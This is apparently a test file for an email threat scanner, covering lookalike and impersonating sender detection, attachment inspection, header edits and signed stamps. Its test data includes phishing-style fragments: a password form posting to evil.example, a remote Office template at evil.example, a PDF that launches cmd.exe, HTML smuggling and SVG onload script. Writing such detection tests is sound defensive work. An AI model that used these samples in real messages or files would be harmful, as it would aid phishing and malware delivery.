import { test } from "node:test";
import assert from "node:assert/strict";
import { randomBytes } from "node:crypto";
import { deflateSync } from "node:zlib";
import { editDistance, matchImpersonation, matchLookalike, permutations, registrable, skeleton } from "../../src/security/lookalike.js";
import { flatten, inspectFile, sniff } from "../../src/security/inspect.js";
import { editHeaders } from "../../src/security/headers.js";
import { dmarcFailed, judge, Scanner } from "../../src/security/threats.js";
import { decryptBlob, encryptBlob } from "../../src/security/keys.js";
import { stampFor, verifyStamp } from "../../src/security/stamp.js";
import { makeZip } from "../zip-builder.js";

const codes = (name: string, data: Buffer | string) => flatten(inspectFile(name, Buffer.isBuffer(data) ? data : Buffer.from(data))).map((f) => `${f.severity}:${f.code}`);

test("registrable domains and skeletons", () => {
  assert.equal(registrable("mail.frequentresearch.com"), "frequentresearch.com");
  assert.equal(registrable("a.b.example.co.in"), "example.co.in");
  assert.equal(skeleton("frequentresearch"), skeleton("frequentresearch"));
  assert.equal(skeleton("rnicrosoft"), skeleton("microsoft"));
  assert.equal(skeleton("paypa1"), skeleton("paypal"));
  assert.equal(skeleton("аpple"), skeleton("apple")); // Cyrillic а
  assert.equal(editDistance("frequentresearch", "frequentreseacrh"), 1);
  assert.equal(editDistance("abc", "xyz", 1), 2);
});

test("lookalike sender domains are caught, the real ones are not", () => {
  const own = ["frequentresearch.com"];
  assert.equal(matchLookalike("frequentresearch.com", own), null);
  assert.equal(matchLookalike("mail.frequentresearch.com", own), null);
  assert.equal(matchLookalike("gmail.com", own), null);
  assert.equal(matchLookalike("frequentreserch.com", own)?.technique, "typo");
  assert.equal(matchLookalike("frequentresaerch.com", own)?.technique, "typo");
  assert.equal(matchLookalike("frequentresearch.co", own)?.technique, "different_ending");
  assert.equal(matchLookalike("frequentresearch.co.in", own)?.technique, "different_ending");
  assert.equal(matchLookalike("frequentr3search.com", own)?.technique, "lookalike_characters");
  assert.equal(matchLookalike("frequentresearch-billing.com", own)?.technique, "added_word");
  assert.equal(matchLookalike("frequentresearch.com.verify-login.io", own)?.technique, "subdomain_trick");
  // Punycode for "frеquentresearch.com" with a Cyrillic е.
  const idn = new URL(`https://frеquentresearch.com`).hostname;
  assert.ok(idn.startsWith("xn--"));
  assert.equal(matchLookalike(idn, own)?.technique, "homoglyph");
  assert.match(matchLookalike(idn, own)!.explanation, /another alphabet/);
  // Short names don't produce noise.
  assert.equal(matchLookalike("ab.com", ["ac.com"]), null);
});

test("display-name impersonation", () => {
  const people = [{ name: "Kunal Sharma", addresses: ["kunal@frequentresearch.com"] }];
  const own = ["frequentresearch.com"];
  assert.equal(matchImpersonation("Kunal Sharma", "kunal@frequentresearch.com", people, own), null);
  assert.ok(matchImpersonation("Kunal Sharma", "ceo.office@gmail.com", people, own));
  assert.ok(matchImpersonation("SHARMA, Kunal", "k.sharma1@outlook.com", people, own));
  assert.ok(matchImpersonation("Kunal Sharma (CEO)", "k@proton.me", people, own));
  assert.equal(matchImpersonation("Kunal", "kunal@gmail.com", people, own), null);
  assert.equal(matchImpersonation("Ravi Kumar", "ravi@gmail.com", people, own), null);
  assert.equal(matchImpersonation("kunal@frequentresearch.com", "attacker@evil.example", people, own)?.score, 85);
});

test("lookalike watch permutations", () => {
  const p = permutations("frequentresearch.com");
  const d = new Set(p.map((x) => x.domain));
  for (const want of ["frequentresearch.co", "frequentresearch.in", "frequentreserch.com", "frequentr3search.com", "frequentresearch-login.com", "frequentrseearch.com"]) assert.ok(d.has(want), want);
  assert.ok(!d.has("frequentresearch.com"));
  assert.ok(p.length <= 400);
});

test("file types are sniffed from content", () => {
  assert.equal(sniff(Buffer.from("MZ\x90\x00")), "exe");
  assert.equal(sniff(Buffer.from("%PDF-1.7\n")), "pdf");
  assert.equal(sniff(makeZip([{ name: "a.txt", data: "hi" }])), "zip");
  assert.equal(sniff(Buffer.from("<html><body><form>")), "html");
  assert.equal(sniff(Buffer.from('<?xml version="1.0"?><svg xmlns="x">')), "svg");
});

test("attachment inspection finds what attacks use", () => {
  assert.deepEqual(codes("report.pdf", "%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj"), []);
  assert.deepEqual(codes("photo.jpg", Buffer.from([0xff, 0xd8, 0xff, 0xe0, 1, 2, 3])), []);
  assert.ok(codes("invoice.pdf.exe", "MZ....").includes("high:double_extension"));
  assert.ok(codes("invoice.exe", "MZ....").includes("high:program"));
  assert.ok(codes("invoice.pdf", "MZ\x90\x00 this program").includes("high:disguised"));
  assert.ok(codes("invoice‮fdp.exe", "MZ").includes("high:name_trick"));
  assert.ok(codes("statement.iso", Buffer.alloc(10)).includes("high:disk_image"));
  // PDF JavaScript, also when hidden in a compressed stream or with #-escaped names.
  assert.ok(codes("a.pdf", "%PDF-1.4\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>").includes("high:pdf_javascript"));
  const hidden = deflateSync(Buffer.from("<< /S /Launch /F (cmd.exe) >>"));
  assert.ok(codes("b.pdf", Buffer.concat([Buffer.from("%PDF-1.5\n4 0 obj << /Filter /FlateDecode >> stream\n"), hidden, Buffer.from("\nendstream endobj")])).includes("high:pdf_launch"));
  assert.ok(codes("c.pdf", "%PDF-1.4\n<< /S /J#61vaScript >>").includes("high:pdf_javascript"));
  // Office.
  const docm = makeZip([{ name: "[Content_Types].xml", data: "<Types/>" }, { name: "word/document.xml", data: "<w:document/>" }, { name: "word/vbaProject.bin", data: "x" }]);
  assert.ok(codes("Payslip.docm", docm).includes("high:macros"));
  const remote = makeZip([{ name: "[Content_Types].xml", data: "<Types/>" }, { name: "word/_rels/settings.xml.rels", data: '<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/>' }]);
  assert.ok(codes("Offer.docx", remote).includes("high:remote_template"));
  const clean = makeZip([{ name: "[Content_Types].xml", data: "<Types/>" }, { name: "word/document.xml", data: "<w:document>Hello</w:document>" }]);
  assert.deepEqual(codes("Letter.docx", clean), []);
  const ole = Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.from("_VBA_PROJECT", "utf16le"), Buffer.from("Sub AutoOpen()")]);
  assert.ok(codes("old.doc", ole).includes("high:macros"));
  assert.ok(codes("old.doc", ole).includes("high:auto_macro"));
  assert.ok(codes("x.rtf", "{\\rtf1 {\\object\\objemb\\objupdate {\\*\\objdata 0105000002000000}}}").includes("high:rtf_exploit"));
  // Archives: programs inside, nested, password-protected.
  assert.ok(codes("docs.zip", makeZip([{ name: "readme.txt", data: "hello" }, { name: "scan.js", data: "WScript.Shell" }])).some((c) => c === "high:program"));
  const nested = makeZip([{ name: "inner.zip", data: makeZip([{ name: "Invoice.pdf.lnk", data: Buffer.from([0x4c, 0, 0, 0, 1, 0x14, 2, 0]) }]) }]);
  const f = flatten(inspectFile("outer.zip", nested));
  assert.ok(f.some((x) => x.code === "double_extension" && x.file === "outer.zip → inner.zip → Invoice.pdf.lnk"));
  assert.ok(codes("secret.zip", makeZip([{ name: "invoice.exe", data: "MZ", encrypted: true }])).includes("high:encrypted_archive"));
  assert.ok(codes("secret.zip", makeZip([{ name: "notes.txt", data: "x", encrypted: true }])).includes("medium:encrypted_archive"));
  assert.deepEqual(codes("photos.zip", makeZip([{ name: "a.txt", data: "hello" }])), []);
  // HTML.
  assert.ok(codes("Secure Message.html", '<html><form action="https://evil.example/p"><input type="password" name=p></form>').includes("high:credential_form"));
  assert.ok(codes("Doc.htm", "<html><script>var b=new Blob([atob('TVo=')]);a.download='x.iso';</script>").includes("high:html_smuggling"));
  assert.ok(codes("logo.svg", '<svg xmlns="http://www.w3.org/2000/svg" onload="location=1">').includes("high:svg_script"));
  assert.deepEqual(codes("newsletter.html", "<html><body><p>Hello</p></body></html>"), []);
});

test("judge: actions follow settings, trusted senders still get attachment checks", () => {
  const base = { fromAddress: "billing@frequentreserch.com", fromName: "Accounts", replyTo: [], subject: "Invoice", messageId: null, authResults: null, attachments: [] };
  const settings = { lookalike_action: "quarantine", impersonation_action: "warn", attachment_action: "quarantine", vips: [], protected_domains: [], trusted_senders: [], quarantine_days: 30 } as any;
  const ctx = { settings, ownDomains: ["frequentresearch.com"], people: [{ name: "Kunal Sharma", addresses: ["kunal@frequentresearch.com"] }] };
  assert.equal(judge(base, null, ctx).action, "quarantine");
  assert.equal(judge(base, null, { ...ctx, settings: { ...settings, lookalike_action: "warn" } }).action, "warn");
  assert.equal(judge(base, null, { ...ctx, settings: { ...settings, lookalike_action: "off" } }).action, "deliver");
  assert.equal(judge({ ...base, fromAddress: "a@gmail.com", fromName: "Kunal Sharma" }, null, ctx).action, "warn");
  assert.equal(judge({ ...base, fromAddress: "a@gmail.com" }, null, ctx).action, "deliver");
  const exe = inspectFile("x.exe", Buffer.from("MZ"));
  const trusted = { ...ctx, settings: { ...settings, trusted_senders: ["frequentreserch.com"] } };
  assert.equal(judge(base, null, trusted).action, "deliver");
  assert.equal(judge({ ...base, attachments: [exe] }, null, trusted).action, "quarantine");
  assert.equal(judge(null, "timeout", ctx).action, "quarantine");
  // Spoofed own domain (DMARC failed).
  const spoof = { ...base, fromAddress: "kunal@frequentresearch.com", fromName: "Kunal Sharma", authResults: "mx.sampmail.test; dmarc=fail (p=none) header.from=frequentresearch.com" };
  assert.ok(judge(spoof, null, ctx).kinds.includes("spoof"));
  assert.equal(dmarcFailed("x; dmarc=pass header.from=a.com", "a.com"), false);
  // Reply-To pointing at a lookalike.
  assert.ok(judge({ ...base, fromAddress: "x@gmail.com", replyTo: ["ceo@frequentresearch.co"] }, null, ctx).reasons.some((r) => r.code?.startsWith("reply_to_")));
});

test("header edits keep the body byte-for-byte", () => {
  const body = Buffer.from("caf\xc3\xa9 body\r\n\r\nline", "latin1");
  const raw = Buffer.concat([Buffer.from("From: a@b.c\r\nSubject: Hello\r\n  world\r\nX-SampMail-Threat: forged\r\n\r\n"), body]);
  const out = editHeaders(raw, { remove: ["x-sampmail-threat"], add: [["X-SampMail-Threat", "v=1"]], subjectTag: "[Caution]" });
  const s = out.toString("latin1");
  assert.ok(s.startsWith("X-SampMail-Threat: v=1\r\n"));
  assert.ok(!s.includes("forged"));
  assert.ok(s.includes("Subject: [Caution] Hello\r\n  world"));
  assert.ok(out.subarray(out.length - body.length).equals(body));
});

test("signed stamps and encrypted blobs", () => {
  const k = randomBytes(32), id = "6f1c2a7e-1111-4222-8333-944455556666";
  const s = stampFor(k, id, "warn");
  assert.deepEqual(verifyStamp(k, s), { eventId: id, action: "warn" });
  assert.equal(verifyStamp(k, s.replace("warn", "released")), null);
  assert.equal(verifyStamp(randomBytes(32), s), null);
  const dek = randomBytes(32);
  const b = encryptBlob(dek, 3, Buffer.from("secret mail"), "org:quarantine");
  assert.equal(decryptBlob(dek, b, "org:quarantine").toString(), "secret mail");
  assert.throws(() => decryptBlob(dek, b, "org:backup"));
  assert.throws(() => decryptBlob(randomBytes(32), b, "org:quarantine"));
});

test("the scanner runs in a worker thread and reads real MIME", async () => {
  const raw = [
    "From: \"Kunal Sharma\" <kunal.sharma@gmail.example>", "To: ravi@frequentresearch.com", "Reply-To: kunal@frequentresearch.co", "Subject: Urgent payment", "Message-ID: <a1@x>",
    "MIME-Version: 1.0", 'Content-Type: multipart/mixed; boundary="b"', "", "--b", "Content-Type: text/plain", "", "Please pay today.", "--b",
    'Content-Type: application/octet-stream; name="Invoice.pdf.exe"', "Content-Transfer-Encoding: base64", 'Content-Disposition: attachment; filename="Invoice.pdf.exe"', "",
    Buffer.from("MZ\x90\x00").toString("base64"), "--b--", "",
  ].join("\r\n");
  const r = await new Scanner().scan(Buffer.from(raw));
  assert.equal(r.fromName, "Kunal Sharma");
  assert.deepEqual(r.replyTo, ["kunal@frequentresearch.co"]);
  assert.equal(r.attachments[0].name, "Invoice.pdf.exe");
  assert.ok(r.attachments[0].findings.some((f) => f.code === "double_extension"));
});
